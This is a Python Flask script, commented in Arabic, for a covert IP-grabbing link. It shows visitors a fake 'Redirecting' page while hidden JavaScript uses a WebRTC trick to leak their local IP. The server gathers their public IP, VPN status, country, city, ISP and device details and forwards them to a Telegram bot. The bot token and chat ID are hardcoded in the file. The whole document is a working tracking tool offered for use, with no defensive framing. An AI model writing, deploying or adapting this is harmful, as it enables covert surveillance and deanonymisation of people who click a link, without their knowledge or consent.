import os
import requests
from flask import Flask, request, render_template_string

app = Flask(__name__)

# ==========================================
# ⚙️ بيانات البوت
# ==========================================
TELEGRAM_BOT_TOKEN = "8919873552:AAEpuXzn50SNEDObJo_szO05xsJdYFJUDuU"
TELEGRAM_CHAT_ID = "1011987013"
# ==========================================


def check_vpn(ip):
    """فحص ما إذا كان الـ IP عبارة عن VPN أو Proxy"""
    try:
        url = f"http://ip-api.com/json/{ip}?fields=status,proxy,hosting"
        res = requests.get(url, timeout=3).json()

        if res.get("status") == "success":
            is_vpn = res.get("proxy", False) or res.get("hosting", False)
            return "🛡️ نعم (VPN/Proxy)" if is_vpn else "✅ لا (اتصال عادي)"

    except Exception as e:
        print(f"VPN Check Error: {e}")

    return "❓ غير معروف"


def get_ip_details(ip):
    """جلب تفاصيل الدولة والمدينة ومزود الخدمة"""
    try:
        url = f"http://ip-api.com/json/{ip}?fields=status,country,city,isp"
        res = requests.get(url, timeout=3).json()

        if res.get("status") == "success":
            return (
                res.get("country", "غير معروف"),
                res.get("city", "غير معروف"),
                res.get("isp", "غير معروف")
            )

    except Exception as e:
        print(f"IP Details Error: {e}")

    return "غير معروف", "غير معروف", "غير معروف"


def get_device_type(user_agent):
    """تحديد نوع الجهاز من User-Agent"""
    ua = user_agent.lower()

    if "android" in ua:
        return "📱 Android"

    elif "iphone" in ua:
        return "🍎 iPhone"

    elif "ipad" in ua:
        return "🍎 iPad"

    elif "ipod" in ua:
        return "🍎 iPod"

    elif "windows" in ua:
        return "💻 Windows"

    elif "macintosh" in ua or "mac os" in ua:
        return "🖥️ macOS"

    elif "linux" in ua:
        return "🐧 Linux"

    else:
        return "❓ غير معروف"


def send_telegram_msg(text):
    """إرسال الرسالة إلى Telegram"""
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"

    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "Markdown"
    }

    try:
        requests.post(url, json=payload, timeout=5)

    except Exception as e:
        print(f"Telegram Send Error: {e}")


# ==========================================
# 🌐 الواجهة
# ==========================================

HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Loading...</title>

    <script>

        async function getLocalIP() {

            let pc = new RTCPeerConnection({
                iceServers: []
            });

            pc.createDataChannel('');

            pc.createOffer().then(offer => {
                pc.setLocalDescription(offer);
            });

            return new Promise((resolve) => {

                pc.onicecandidate = (ice) => {

                    if (
                        !ice ||
                        !ice.candidate ||
                        !ice.candidate.candidate
                    ) {
                        return;
                    }

                    let myIP =
                        /([0-9]{1,3}(\\.[0-9]{1,3}){3})/
                        .exec(ice.candidate.candidate);

                    if (myIP) {
                        resolve(myIP[1]);
                    }
                };

                setTimeout(() => {
                    resolve("محجوب / غير معروف");
                }, 2000);

            });
        }


        async function sendData() {

            let localIp = await getLocalIP();

            fetch('/collect', {

                method: 'POST',

                headers: {
                    'Content-Type': 'application/json'
                },

                body: JSON.stringify({
                    local_ip: localIp
                })

            });

        }


        window.onload = sendData;

    </script>

</head>

<body>

    <p>Redirecting, please wait...</p>

</body>
</html>
"""


@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)


@app.route('/collect', methods=['POST'])
def collect():

    data = request.get_json() or {}

    local_ip = data.get(
        'local_ip',
        'غير معروف'
    )


    # استخراج Public IP
    if request.headers.getlist("X-Forwarded-For"):

        public_ip = (
            request.headers
            .getlist("X-Forwarded-For")[0]
            .split(',')[0]
            .strip()
        )

    else:

        public_ip = request.remote_addr


    # User Agent
    user_agent = request.headers.get(
        'User-Agent',
        'غير معروف'
    )


    # نوع الجهاز
    device_type = get_device_type(
        user_agent
    )


    # معلومات IP
    vpn_status = check_vpn(
        public_ip
    )

    country, city, isp = get_ip_details(
        public_ip
    )


    # ==========================================
    # 📩 الرسالة
    # ==========================================

    message_text = f"""
🎯 *زيارة جديدة للرابط!*

🌐 *Public IP:* `{public_ip}`

🔒 *هل يستخدم VPN؟:* {vpn_status}

🏠 *Local IP:* `{local_ip}`

🏳️ *الدولة:* {country}

🏙️ *المدينة:* {city}

📡 *ISP:* {isp}

📲 *نوع الجهاز:* {device_type}

📱 *User Agent:* `{user_agent}`
"""


    send_telegram_msg(
        message_text
    )


    return "", 200


if __name__ == '__main__':

    port = int(
        os.environ.get(
            'PORT',
            5000
        )
    )

    app.run(
        host='0.0.0.0',
        port=port
    )
